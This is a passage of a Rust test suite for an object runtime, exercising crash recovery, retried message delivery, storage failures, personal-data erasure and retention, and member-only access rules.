    let mut rt = boot(0.0);
    let call = |id: &str, method: &str, args: Json| Input::Call { object: format!("Cart/{id}"), method: method.into(), args: args.as_array().unwrap().clone(), reply: Some(1), call: None, caller: who("", &[]) };
    let ok = || json!({ "status": 200, "headers": {}, "body": "" });
    let items = |rt: &mut Runtime, id: &str| state(rt, 9.0, &format!("Cart/{id}"))["items"].clone();

    let id = fetches(&rt.handle(1.0, call("a", "check", json!(["x"]))))[0];
    rt.handle(2.0, answered(id, ok()));
    let held = fetches(&rt.handle(3.0, call("busy", "hold", json!([]))))[0];
    rt.handle(4.0, call("b", "turn", json!(["y"])));
    rt.handle(5.0, answered(held, ok()));
    // A call that failed after its wait changed nothing, so it does not disturb one still waiting.
    rt.handle(6.0, call("c", "add", json!(["first"])));
    let one = fetches(&rt.handle(6.0, call("c", "check", json!(["z"]))))[0];
    let two = fetches(&rt.handle(6.0, call("c", "check", json!(["lost"]))))[0];
    rt.handle(7.0, Input::EffectDone { id: two, ok: None, error: Some("offline".into()), field: None, unreachable: false });
    rt.handle(8.0, answered(one, ok()));
    // One deleted before the wait stays deleted.
    let end = Input::Call { object: "Job/d".into(), method: "end".into(), args: vec![], reply: Some(1), call: None, caller: Some(Caller::trusted()) };
    let id = fetches(&rt.handle(8.0, end))[0];
    rt.handle(8.0, answered(id, ok()));
    assert!(!store.0.borrow().data.contains_key("Job/d"));

    let mut again = boot(9.0);
    for (id, want) in [("a", json!(["x"])), ("b", json!(["y"])), ("c", json!(["first", "z"]))] {
        assert_eq!(items(&mut rt, id), want, "{id}");
        assert_eq!(items(&mut again, id), want, "{id} after a restart");
    }
}

#[test]
fn a_message_tried_again_calls_another_server_once() {
    let src = r#"@server @read("anyone") object Ledger {
  sum: number = 0
  @allow("anyone") add(n: number) { this.sum += n }
}
@server @read("anyone") object Order {
  paid: boolean = false
  @allow("anyone") pay(n: number) { this.deliver(Order.get("o1"), "settle", n) }
  @allow("anyone") settle(n: number) { this.paid = true; Ledger.get("main").add(n) }
}"#;
    let store = Flaky::default();
    let opts = Options { server: true, render: false, remote_classes: vec!["Ledger".into()], ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), opts).unwrap().0;
    rt.handle(0.0, Input::Entropy { bytes: "aa".repeat(32) });
    *store.3.borrow_mut() = "Order/o1".into();
    call_as(&mut rt, 1.0, "Order/from", "pay", json!([5]), who("", &[])).unwrap();
    for t in [2000.0, 5000.0, 10_000.0] {
        rt.handle(t, Input::Tick);
    }
    let queued = || store.0.0.borrow().data.get("tj:outbox").map_or(0, |text| text.matches("\"Ledger/main\"").count());
    assert_eq!(queued(), 0, "nothing was saved, so nothing is asked of the other server");
    assert_eq!(call_as(&mut rt, 10_001.0, "Order/o1", "settle", json!([5]), who("", &[])).unwrap_err().0, Some(503));
    assert_eq!(queued(), 0, "nor for a request that was refused");
    store.3.borrow_mut().clear();
    for t in [30_000.0, 30_001.0] {
        rt.handle(t, Input::Tick);
    }
    assert_eq!(state(&mut rt, 30_002.0, "Order/o1")["paid"], json!(true));
    assert_eq!(queued(), 1);
}

/// A disk that fails saves of the records whose key starts with `prefix`: after `skip` of them,
/// `fails` in a row.
#[derive(Clone, Default)]
struct FailsSome(Shared, Rc<RefCell<Plan>>);

#[derive(Default)]
struct Plan {
    prefix: &'static str,
    skip: usize,
    fails: usize,
}

impl Store for FailsSome {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.commit(&[(key.into(), Some(value.into()))])
    }
    fn commit(&mut self, writes: &[(String, Option<String>)]) -> Result<(), String> {
        let mut plan = self.1.borrow_mut();
        self.0.commit_unless(writes, |key, _| {
            if plan.fails == 0 || !key.starts_with(plan.prefix) {
                return None;
            }
            if plan.skip > 0 {
                plan.skip -= 1;
                return None;
            }
            plan.fails -= 1;
            Some("disk error".into())
        })
    }
    fn remove(&mut self, key: &str) -> Result<(), String> {
        self.0.remove(key)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
}

#[test]
fn one_failed_save_never_loses_an_approved_action_without_a_word() {
    let mut failed = 0;
    for (prefix, skip) in ["AgentAction/", "AskInbox/", "Till/", "tj:alarm/", "tj:message/"].into_iter().flat_map(|p| (0..4).map(move |n| (p, n))) {
        let store = FailsSome::default();
        let opts = Options { server: true, render: false, ..Options::new(0.0, 7) };
        let mut rt = Runtime::boot(compile(APPROVING).unwrap(), Box::new(store.clone()), opts).unwrap().0;
        rt.handle(0.0, Input::Entropy { bytes: "ab".repeat(32) });
        let mut a = Approving { rt, store: store.0.clone() };
        a.agent(1.0, who("key:sam", &["staff"]), "user:boss", json!({ "order": "A1", "amount": 40 }));
        *store.1.borrow_mut() = Plan { prefix, skip, fails: 1 };
        let ask = a.asks(2.0, "user:boss")[0]["id"].clone();
        let mut yes = |now: f64| call_as(&mut a.rt, now, "AskInbox/user:boss", "respond", json!([ask, "yes", "", null]), who("user:boss", &[]));
        // Told that their yes was not saved, the approver answers again.
        if yes(2.0).is_err() {
            yes(3.0).unwrap();
        }
        for t in [4.0, 1500.0, 3000.0, 3.0 * DAY, 6.0 * DAY] {
            a.rt.handle(t, Input::Tick);
        }
        failed += usize::from(store.1.borrow().fails == 0);
        let case = format!("{prefix} after {skip}");
        let notes = state(&mut a.rt, 7.0 * DAY, "NoteInbox/key:sam")["list"].to_string();
        let ran = a.log(7.0 * DAY).as_array().unwrap().len();
        assert_eq!(ran, usize::from(!notes.contains("refund failed")), "{case}: {notes}");
        assert_eq!(a.actions_left(), 0, "{case}");
    }
    assert!(failed >= 8, "{failed} saves failed");
}

#[test]
fn a_full_disk_does_not_keep_the_server_busy() {
    let src = r#"@server @read("anyone") object Box {
  n: number = 0
  @allow("anyone") later() { this.schedule(10, "add") }
  @allow("anyone") add() { this.n += 1 }
}"#;
    let store = FailsSome::default();
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut rt, 1.0, "Box/a", "later", json!([]), who("", &[])).unwrap();
    *store.1.borrow_mut() = Plan { prefix: "Box/", skip: 0, fails: usize::MAX };
    // As the host does: one tick each time the runtime asks for it.
    let mut ticks = 0;
    while let Some(at) = rt.next_wake().filter(|at| *at < 10_000.0) {
        rt.handle(at.max(20.0), Input::Tick);
        ticks += 1;
        assert!(ticks < 50);
    }
    assert!(ticks > 5, "it is tried again: {ticks}");
    *store.1.borrow_mut() = Plan::default();
    for t in [11_000.0, 12_000.0, 13_000.0] {
        rt.handle(t, Input::Tick);
    }
    assert_eq!(state(&mut rt, 14_000.0, "Box/a")["n"], json!(1), "once");
}

/// `FailsSome`, which also cannot destroy the key of a `Profile` when the flag says so.
struct KeepsKeys(FailsSome, bool);

impl Store for KeepsKeys {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.0.save(key, value)
    }
    fn commit(&mut self, writes: &[(String, Option<String>)]) -> Result<(), String> {
        self.0.commit(writes)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
    fn forget(&mut self, key: &str) -> Result<(), String> {
        if self.1 && key.starts_with("Profile/") { Err("busy".into()) } else { Ok(()) }
    }
}

#[test]
fn what_an_erasure_that_stopped_part_way_did_erase_stays_erased() {
    let src = r#"const lawfulBasis = { account: "contract" }
@server @read("owner") object Account {
  @pii("contact", "account") email: string = ""
  @allow("owner") set(v: string) { this.email = v }
}
@server @read("owner") object Profile {
  @pii("contact", "account") phone: string = ""
  @allow("owner") set(v: string) { this.phone = v }
}"#;
    let boot = |disk: &FailsSome, keeps_key: bool| {
        let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(KeepsKeys(disk.clone(), keeps_key)), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
        for object in ["Account/user:ana", "Profile/user:ana"] {
            call_as(&mut rt, 1.0, object, "set", json!(["secret"]), who("user:ana", &[])).unwrap();
        }
        rt
    };
    let stored = |disk: &FailsSome, key: &str| disk.0.0.borrow().data[key].clone();

    // The second object's key cannot be destroyed: the first one's is, so its blank is saved.
    let disk = FailsSome::default();
    let mut rt = boot(&disk, true);
    assert!(rt.erase_subject("user:ana", None).is_err());
    for t in [10.0, 20.0, 2000.0] {
        rt.handle(t, Input::Tick);
    }
    assert!(!stored(&disk, "Account/user:ana").contains("secret"));

    // The blanks cannot be saved: the operator is told, and trying again erases both.
    let disk = FailsSome::default();
    let mut rt = boot(&disk, false);
    *disk.1.borrow_mut() = Plan { prefix: "Profile/", skip: 0, fails: 1 };
    assert_eq!(rt.erase_subject("user:ana", None).err().map(|e| e.0), Some(503));
    let done = rt.erase_subject("user:ana", None).unwrap_or_else(|e| panic!("{e:?}"));
    for object in ["Account/user:ana", "Profile/user:ana"] {
        assert!(!stored(&disk, object).contains("secret"), "{object}");
        assert!(done.outputs.iter().any(|o| matches!(o, Output::Changed { object: changed, state: Json::Null, .. } if changed == object)), "open screens are told: {object}");
    }
}

#[test]
fn retention_reports_lists_only_once_they_are_saved() {
    let src = r#"type Booker = { customer: string, at: number }
@server @read("staff") @retain("1d") object Day {
  @pii("contact", "booking") @by("customer", "at") bookers: Booker[] = []
  @allow("signedIn") book() { this.bookers.push({ customer: caller.id, at: Date.now() }) }
}"#;
    let disk = FailsOnce::default();
    let mut rt = disk.boot(src, 0.0, 0);
    for day in ["Day/mon", "Day/tue"] {
        call_as(&mut rt, 1000.0, day, "book", json!([]), who("user:ana", &[])).unwrap();
    }
    *disk.1.borrow_mut() = Some("Day/tue");
    let reported = |out: &[Output]| erased_outputs(out).into_iter().map(|(object, _)| object).collect::<Vec<_>>();
    assert!(reported(&rt.handle(1.5 * DAY, Input::Tick)).is_empty());
    assert_eq!(reported(&rt.handle(1.6 * DAY, Input::Tick)), ["Day/mon#bookers", "Day/tue#bookers"]);
}

/// A disk that remembers how it stood after every commit, as a crash could leave it.
#[derive(Clone, Default)]
struct Crashes(Shared, Rc<RefCell<Vec<std::collections::BTreeMap<String, String>>>>);

impl Store for Crashes {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.commit(&[(key.into(), Some(value.into()))])
    }
    fn commit(&mut self, writes: &[(String, Option<String>)]) -> Result<(), String> {
        self.0.commit(writes)?;
        self.1.borrow_mut().push(self.0.0.borrow().data.clone());
        Ok(())
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
}

#[test]
fn a_crash_at_any_moment_neither_loses_nor_repeats_a_message() {
    let src = r#"@server @read("anyone") object Box {
  got: string[] = []
  @allow("anyone") start() {
    this.got.push("start")
    this.deliver(Box.get("b"), "pass", "one")
    this.deliver(Box.get("b"), "put", "two")
    this.deliver(Box.get("busy"), "turn", "three")
    this.deliver(Box.get("b"), "bad")
  }
  pass(t: string) { this.got.push(t); this.deliver(Box.get("c"), "both", t) }
  both(t: string) { this.put(t); Box.get("d").put(t) }
  put(t: string) { this.got.push(t) }
  bad() { this.got.push("bad"); throw new Error("no") }
  @exclusive turn(t: string) { this.got.push(t) }
  @allow("anyone") @exclusive async hold() { await fetch("https://x.test/") }
}"#;
    let disk = Crashes::default();
    let boot = |store: Box<dyn Store>, now: f64| Runtime::boot(compile(src).unwrap(), store, Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0;
    let boxes = |rt: &mut Runtime| ["a", "b", "c", "d", "busy"].map(|id| state(rt, 9000.0, &format!("Box/{id}"))["got"].clone());
    let want = [json!(["start"]), json!(["one", "two"]), json!(["one"]), json!(["one"]), json!(["three"])];

    let mut rt = boot(Box::new(disk.clone()), 0.0);
    let hold = Input::Call { object: "Box/busy".into(), method: "hold".into(), args: vec![], reply: Some(1), call: None, caller: who("", &[]) };
    let held = fetches(&rt.handle(1.0, hold))[0];
    disk.1.borrow_mut().clear();
    call_as(&mut rt, 2.0, "Box/a", "start", json!([]), who("", &[])).unwrap();
    for t in [3.0, 4.0, 5.0] {
        rt.handle(t, Input::Tick);
    }
    // It waits for its turn, and a crash would not lose it.
    assert!(disk.0.messages().iter().any(|m| m.contains("three")));
    rt.handle(6.0, answered(held, json!({ "status": 200, "headers": {}, "body": "" })));
    assert_eq!(boxes(&mut rt), want);
    assert!(disk.0.messages().is_empty());

    let crashes = disk.1.take();
    assert!(crashes.len() >= 6, "{}", crashes.len());
    for (n, left) in crashes.into_iter().enumerate() {
        let store = Shared::default();
        store.0.borrow_mut().data = left;
        let mut rt = boot(Box::new(store.clone()), 100.0);
        for t in [100.0, 101.0, 102.0, 103.0] {
            rt.handle(t, Input::Tick);
        }
        assert_eq!(boxes(&mut rt), want, "after commit {n}");
        assert!(store.messages().is_empty(), "after commit {n}");
    }
}

#[test]
fn the_alarm_and_message_lists_of_an_older_version_are_taken_over() {
    let src = r#"@server @read("anyone") object Box {
  got: string[] = []
  @allow("anyone") start() { this.schedule(1000, "put", "alarm"); this.deliver(Box.get("b"), "put", "message") }
  put(t: string) { this.got.push(t) }
}"#;
    // The records one call leaves, kept as that version kept them: each list in one record.
    let disk = Crashes::default();
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(disk.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut rt, 1.0, "Box/a", "start", json!([]), who("", &[])).unwrap();
    let mut data = disk.1.borrow()[0].clone();
    let message: Json = serde_json::from_str(&data[&*data.keys().find(|k| k.starts_with("tj:message/")).unwrap().clone()]).unwrap();
    data.retain(|key, _| !key.starts_with("tj:message/") && !key.starts_with("tj:alarm/"));
    data.insert("tj:alarms".into(), json!(["Box/a"]).to_string());
    data.insert("tj:messages".into(), json!([message]).to_string());
    let store = Shared::default();
    store.0.borrow_mut().data = data;

    let mut rt = boot_as(src, store.clone(), 10.0, true).0;
    assert!(!store.0.borrow().data.keys().any(|k| k == "tj:alarms" || k == "tj:messages"));
    drop(rt);
    rt = boot_as(src, store, 20.0, true).0;
    for t in [20.0, 2000.0, 2001.0] {
        rt.handle(t, Input::Tick);
    }
    assert_eq!((&state(&mut rt, 2002.0, "Box/a")["got"], &state(&mut rt, 2002.0, "Box/b")["got"]), (&json!(["alarm"]), &json!(["message"])));
}

#[test]
fn a_message_whose_method_waits_for_a_busy_object_is_kept_until_it_saves() {
    let src = r#"@server @read("anyone") object Box {
  got: string[] = []
  @allow("anyone") start() { this.deliver(Box.get("b"), "pass") }
  pass() { Box.get("busy").turn("x") }
  @exclusive turn(t: string) { this.got.push(t) }
  @allow("anyone") @exclusive async hold() { await fetch("https://x.test/") }
}"#;
    for crash in [true, false] {
        let store = Flaky::default();
        let boot = |now: f64| Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0;
        let mut rt = boot(0.0);
        let hold = Input::Call { object: "Box/busy".into(), method: "hold".into(), args: vec![], reply: Some(1), call: None, caller: who("", &[]) };
        let held = fetches(&rt.handle(1.0, hold))[0];
        call_as(&mut rt, 2.0, "Box/a", "start", json!([]), who("", &[])).unwrap();
        rt.handle(3.0, Input::Tick);
        if crash {
            rt = boot(10.0);
        } else {
            store.1.set(true);
            rt.handle(4.0, Input::EffectDone { id: held, ok: Some(json!({ "status": 200, "headers": {}, "body": "" })), error: None, field: None, unreachable: false });
            store.1.set(false);
        }
        for now in [11.0, 5000.0, 100_000.0] {
            rt.handle(now, Input::Tick);
        }
        assert_eq!(state(&mut rt, 200_000.0, "Box/busy")["got"], json!(["x"]), "crash: {crash}");
    }
}

/// A device's store: one record after another, no room for new ones, or one it cannot delete.
#[derive(Clone, Default)]
struct Phone(Shared, Rc<std::cell::Cell<bool>>, Rc<RefCell<String>>);

impl Store for Phone {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        if self.1.get() && !self.0.0.borrow().data.contains_key(key) {
            return Err("quota".into());
        }
        self.0.save(key, value)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
    fn remove(&mut self, key: &str) -> Result<(), String> {
        if *self.2.borrow() == key {
            return Err("busy".into());
        }
        self.0.remove(key)
    }
}

#[test]
fn a_device_whose_store_fails_starts_and_keeps_its_alarms() {
    let src = r#"object Box {
  n: number = 0
  start() { this.schedule(1000, "put") }
  put() { this.n += 1 }
  both() { Box.get("a").delete(); Box.get("b").delete() }
}"#;
    let boot = |store: &Phone, now: f64| Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { render: false, ..Options::new(now, 7) });
    let store = Phone::default();
    let mut rt = boot(&store, 0.0).unwrap().0;
    for id in ["a", "b"] {
        call(&mut rt, 1.0, &format!("Box/{id}"), "start", json!([])).unwrap();
    }
    // The second of two alarm records cannot be deleted: neither object is.
    *store.2.borrow_mut() = "tj:alarm/Box/b".into();
    assert!(call(&mut rt, 2.0, "Box/c", "both", json!([])).is_err());
    store.2.borrow_mut().clear();

    // Full, and with the list of an older version.
    for id in ["a", "b"] {
        store.0.0.borrow_mut().data.remove(&format!("tj:alarm/Box/{id}")).expect("kept");
    }
    store.0.0.borrow_mut().data.insert("tj:alarms".into(), r#"["Box/a","Box/b"]"#.into());
    store.1.set(true);
    let (mut rt, out) = boot(&store, 10.0).unwrap_or_else(|e| panic!("{}", e.message));
    assert!(out.iter().any(|o| matches!(o, Output::Error { message, .. } if message.contains("quota"))));
    store.1.set(false);
    rt.handle(5000.0, Input::Tick);
    assert_eq!((state(&mut rt, 5001.0, "Box/a")["n"].clone(), state(&mut rt, 5001.0, "Box/b")["n"].clone()), (json!(1), json!(1)));
    boot(&store, 6000.0).unwrap_or_else(|e| panic!("{}", e.message));
    assert!(!store.0.0.borrow().data.contains_key("tj:alarms"), "taken over once there is room");
}

/// A store whose record `Account/ana` is sealed with a key that was destroyed.
struct Shredded(Shared);

impl Store for Shredded {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        if key == "Account/ana" { Err("its key was destroyed".into()) } else { self.0.load(key) }
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.0.save(key, value)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
    fn remove(&mut self, key: &str) -> Result<(), String> {
        self.0.remove(key)
    }
    fn is_erased(&mut self, key: &str) -> Result<bool, String> {
        Ok(key == "Account/ana")
    }
}

#[test]
fn an_erased_record_back_from_a_backup_does_not_stop_the_server() {
    let src = r#"const lawfulBasis = { account: "contract" }
@server @read("owner") object Account {
  @pii("contact", "account") email: string = ""
  @allow("owner") set() { this.email = "x"; this.schedule(100000, "put") }
  put() { this.email = "y" }
}"#;
    let store = Shared::default();
    let mut rt = boot_as(src, store.clone(), 0.0, true).0;
    for id in ["ana", "bo"] {
        call_as(&mut rt, 1.0, &format!("Account/{id}"), "set", json!([]), who(id, &[])).unwrap();
    }
    let before = store.0.borrow().data.clone();
    let (mut rt, out) = Runtime::boot(compile(src).unwrap(), Box::new(Shredded(store.clone())), Options { server: true, render: false, ..Options::new(10.0, 7) }).unwrap_or_else(|e| panic!("{}", e.message));
    assert!(out.iter().any(|o| matches!(o, Output::Error { message, .. } if message.contains("keys of 1 stored"))));
    assert_eq!(store.0.borrow().data["Account/ana"], before["Account/ana"], "left as it is, in case its key comes back");
    assert_eq!(call_as(&mut rt, 11.0, "Account/ana", "set", json!([]), who("ana", &[])).unwrap_err().0, Some(503));
    rt.handle(200_000.0, Input::Tick);
    assert!(store.0.borrow().data["Account/bo"].contains(r#""email":"y""#), "others' timers run");
}

const ROOMS: &str = r#"@server @read("member", "staff") object Room {
  members: string[] = []
  opened: boolean = false
  log: string[] = []
  @allow("signedIn") open() { check(!this.opened, "opened", "taken"); this.opened = true; this.members.push(caller.id) }
  @allow("member") add(who: string) { this.members.push(who) }
  @allow("member") leave() { this.members = this.members.filter(m => m !== caller.id) }
  @allow("member") say(text: string) { this.log.push(text) }
}
@server @read("signedIn") object Party {
  members: string[] = []
  title: string = "Party"
  @read("member") address: string = ""
  @allow("signedIn") host(at: string) { this.address = at; this.members.push(caller.id) }
}"#;

#[test]
fn only_members_read_and_call() {
    let store = Flaky::default();
    let opts = || Options { server: true, render: false, explain: false, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(ROOMS).unwrap(), Box::new(store.clone()), opts()).unwrap().0;
    let (ana, bo, anon) = (who("user:ana", &[]), who("user:bo", &[]), who("", &[]));
    let get = |rt: &mut Runtime, key: &str, caller: Option<Caller>| reply(&rt.handle(2.0, Input::Get { object: key.into(), reply: Some(1), caller }));
    call_as(&mut rt, 1.0, "Room/r", "open", json!([]), ana.clone()).unwrap();
    call_as(&mut rt, 1.0, "Room/r", "say", json!(["hi"]), ana.clone()).unwrap();
    assert!(call_as(&mut rt, 1.0, "Room/r", "open", json!([]), bo.clone()).is_err());

    // Loaded or not, the answer is the same, and no room looks like another's.
    for restarted in [false, true] {
        if restarted {
            rt = Runtime::boot(compile(ROOMS).unwrap(), Box::new(store.clone()), opts()).unwrap().0;
        }
        let refusal = get(&mut rt, "Room/r", bo.clone()).unwrap_err();
        assert_eq!(refusal, get(&mut rt, "Room/none", bo.clone()).unwrap_err());
        assert!(refusal.contains("not allowed"));
        assert!(get(&mut rt, "Room/r", anon.clone()).is_err());
        assert_eq!(call_as(&mut rt, 2.0, "Room/r", "say", json!(["x"]), bo.clone()).unwrap_err().0, Some(403));
        assert_eq!(call_as(&mut rt, 2.0, "Room/r", "say", json!(["x"]), who("key:s", &["staff"])).unwrap_err().0, Some(403), "a reader by role is no member");
        assert_eq!(rt.stats()["objects"].get("Room").and_then(Json::as_u64).unwrap_or(0), u64::from(!restarted), "asking loads nothing");
    }
    assert_eq!(get(&mut rt, "Room/r", who("key:s", &["staff"])).unwrap()["log"], json!(["hi"]));
    assert_eq!(get(&mut rt, "Room/r", ana.clone()).unwrap()["log"], json!(["hi"]));
    call_as(&mut rt, 3.0, "Room/r", "add", json!(["user:bo"]), ana.clone()).unwrap();
    assert!(get(&mut rt, "Room/r", bo.clone()).is_ok());
    call_as(&mut rt, 4.0, "Room/r", "leave", json!([]), bo.clone()).unwrap();
    assert!(get(&mut rt, "Room/r", bo.clone()).is_err());

    // When the store cannot say who is a member, the caller is told to try again.
    let mut rt = Runtime::boot(compile(ROOMS).unwrap(), Box::new(store.clone()), opts()).unwrap().0;
    store.2.set(true);
    assert_eq!(call_as(&mut rt, 5.0, "Room/r", "say", json!(["x"]), ana.clone()).unwrap_err().0, Some(503));
    store.2.set(false);

    // On a field, it narrows what the object's readers see.
    call_as(&mut rt, 6.0, "Party/p", "host", json!(["1 Main St"]), ana.clone()).unwrap();
    assert_eq!(get(&mut rt, "Party/p", ana).unwrap()["address"], json!("1 Main St"));
    assert_eq!(get(&mut rt, "Party/p", bo).unwrap()["address"], json!(""));
}

#[test]
fn erasing_a_person_takes_them_off_every_members_list() {
    let store = Shared::default();
    let mut rt = boot_as(ROOMS, store.clone(), 0.0, true).0;
    for room in ["Room/a", "Room/b"] {
        call_as(&mut rt, 1.0, room, "open", json!([]), who("user:ana", &[])).unwrap();
        call_as(&mut rt, 1.0, room, "add", json!(["user:bo"]), who("user:ana", &[])).unwrap();
    }
    assert_eq!(rt.export_subject("user:bo").unwrap(), json!({ "Room/a#members": "user:bo", "Room/b#members": "user:bo" }));
    let done = rt.erase_subject("user:bo", None).unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(done.erased, ["Room/a#members", "Room/b#members"]);
    assert!(store.0.borrow().data.iter().filter(|(k, _)| k.starts_with("Room/")).all(|(_, v)| v.contains("user:ana") && !v.contains("user:bo")));
}

#[test]
fn rooms_never_share_their_members() {
    let src = r#"@server @read("member") object Room {
  members: string[] = []
  @allow("signedIn") open() { this.members = [caller.id, "user:bo"] }
  @allow("member") fork(id: string) { Room.get(id).start(this.members) }
  @allow("member") copy(id: string) { Room.get(id).follow(this) }
  @allow("member") add(who: string) { this.members.push(who) }
  start(who: string[]) { this.members = who }
  follow(from: Room) { this.members = from.members }
}"#;
    let store = Shared::default();
    let mut rt = boot_as(src, store.clone(), 0.0, true).0;
    let ana = who("user:ana", &[]);
    for (method, args) in [("open", json!([])), ("fork", json!(["b"])), ("copy", json!(["c"])), ("add", json!(["user:eve"]))] {
        call_as(&mut rt, 1.0, "Room/a", method, args, ana.clone()).unwrap();
    }
    for room in ["Room/b", "Room/c"] {
        assert!(call_as(&mut rt, 2.0, room, "add", json!(["x"]), who("user:eve", &[])).is_err(), "{room}");
        call_as(&mut rt, 2.0, room, "add", json!(["user:cy"]), ana.clone()).unwrap();
    }
    let done = rt.erase_subject("user:bo", None).unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(done.erased, ["Room/a#members", "Room/b#members", "Room/c#members"]);
    assert!(store.0.borrow().data.values().all(|v| !v.contains("user:bo")));
}

#[test]
fn a_device_asks_about_the_rooms_it_keeps_once_someone_signs_in() {
    let src = format!("{ROOMS}\nobject App {{ render() {{ return <Text>hi</Text> }} }}");
    let store = Shared::default();
    let rooms = |store: &Shared| store.0.borrow().data.keys().filter(|k| k.starts_with("Room/")).cloned().collect::<Vec<_>>();
    let sign_in = |rt: &mut Runtime, now: f64, user: &str| {
        let out = rt.handle(now, Input::Identity { user: Some(user.into()), roles: vec![] });
        out.iter().filter_map(|o| if let Output::Subscribe { object, seq } = o { Some((object.clone(), *seq)) } else { None }).collect::<Vec<_>>()
    };
    let mut rt = boot_with(&src, store.clone(), 0.0).0;
    sign_in(&mut rt, 0.5, "user:ana");
    for n in 10..40 {
        rt.handle(1.0, Input::Sync { object: format!("Room/{n}"), state: json!({ "members": ["user:ana"], "log": [] }), seq: Some(n) });
    }
    // No screen shows them now. Asking before the sign-in would be refused. A few are asked
    // about each time, whatever the clock says, also where a number has 32 bits.
    let mut asked = std::collections::BTreeSet::new();
    for start in 0..300 {
        let now = 1.8e12 + f64::from(start) * 7_654_321.0;
        let (mut rt, out) = boot_with(&src, store.clone(), now);
        assert!(!out.iter().any(|o| matches!(o, Output::Subscribe { .. })));
        let some = sign_in(&mut rt, now, "user:ana");
        assert_eq!(some.len(), 10);
        assert!(some.iter().all(|(room, seq)| *room == format!("Room/{seq}")), "{some:?}");
        asked.extend(some);
    }
    assert_eq!(asked.len(), 30);
    let mut rt = boot_with(&src, store.clone(), 5.0).0;
    sign_in(&mut rt, 5.0, "user:ana");
    rt.handle(6.0, Input::Sync { object: "Room/10".into(), state: Json::Null, seq: Some(50) });
    assert_eq!(rooms(&store).len(), 29);
    // A room on the screen is asked about again as well: the host starts a new stream.
    rt.handle(7.0, Input::Sync { object: "Room/11".into(), state: json!({ "members": ["user:ana"], "log": ["x"] }), seq: Some(60) });
    assert!(sign_in(&mut rt, 8.0, "user:ana").contains(&("Room/11".into(), 60)));
    // Someone else signs in: nothing of hers stays, loaded or not.
    sign_in(&mut rt, 9.0, "user:bo");
    assert!(store.0.borrow().data.values().all(|v| !v.contains("user:ana")), "{:?}", store.0.borrow().data);
}

#[test]
fn a_member_rule_needs_the_list_it_goes_by() {
    for src in [
        r#"@server @read("member") object Room { log: string[] = [] }"#,
        r#"@server @read("member") object Room { members: number[] = [] }"#,
        r#"@server @read("signedIn") object Room { n: number = 0
  @allow("member") go() { this.n += 1 } }"#,
    ] {
        let e = compile(src).err().unwrap();
        assert!(e.iter().any(|d| d.message.contains("lists in `members`") && d.hint.as_deref().is_some_and(|h| h.contains("members: string[] = []"))), "{e:?}");
    }
}

/// A target that fails until `open` is called, in each way a message can fail.
const DESK: &str = r#"@server @read("anyone") object Desk {
  ready: boolean = false
  got: string[] = []
  keys: string[] = []
  @allow("anyone") open() { this.ready = true }
  @allow("anyone") send(to: string, method: string, text: string) {
    if (method === "put") { this.deliver(Desk.get(to), "put", text) }
    if (method === "late") { this.deliver(Desk.get(to), "late", text) }
    if (method === "person") { this.deliver(Desk.get(to), "person", { by: text, rooms: [`Room/${text}`] }) }
  }
  put(text: string) { this.got.push(text); check(this.ready, "ready", "the desk is closed") }
  async late(text: string) {
    this.keys.push(crypto.idempotencyKey("pay"))
    await fetch("https://x.test/")
    check(this.ready, "ready", "the desk is closed")
    this.got.push(text)
  }
  person(who: any) { check(this.ready, "ready", "the desk is closed"); this.got.push(who.by) }
}
@server @read("owner") object Mine { n: number = 0 }"#;

fn desk(store: &Flaky, now: f64) -> Runtime {
    Runtime::boot(compile(DESK).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0
}

fn failed(rt: &Runtime) -> Vec<Json> {
    rt.failed_messages()["messages"].as_array().unwrap().clone()
}

#[test]
fn a_message_whose_method_fails_is_listed_until_it_is_sent_again() {
    let store = Flaky::default();
    let mut rt = desk(&store, 0.0);
    call_as(&mut rt, 1.0, "Desk/a", "send", json!(["b", "put", "one"]), who("user:ana", &[])).unwrap();
    rt.handle(2.0, Input::Tick);
    let list = failed(&rt);
    assert_eq!(list.len(), 1, "{list:?}");
    let m = &list[0];
    assert_eq!((&m["from"], &m["to"], &m["method"], &m["caller"], &m["partly"]), (&json!("Desk/a"), &json!("Desk/b"), &json!("put"), &json!("user:ana"), &json!(false)));
    assert_eq!(m["error"], "the desk is closed");
    assert!(m.get("args").is_none(), "what people wrote is not shown");
    assert_eq!(rt.stats()["messages"], json!({ "waiting": 0, "failed": { "Desk.put": 1 } }));
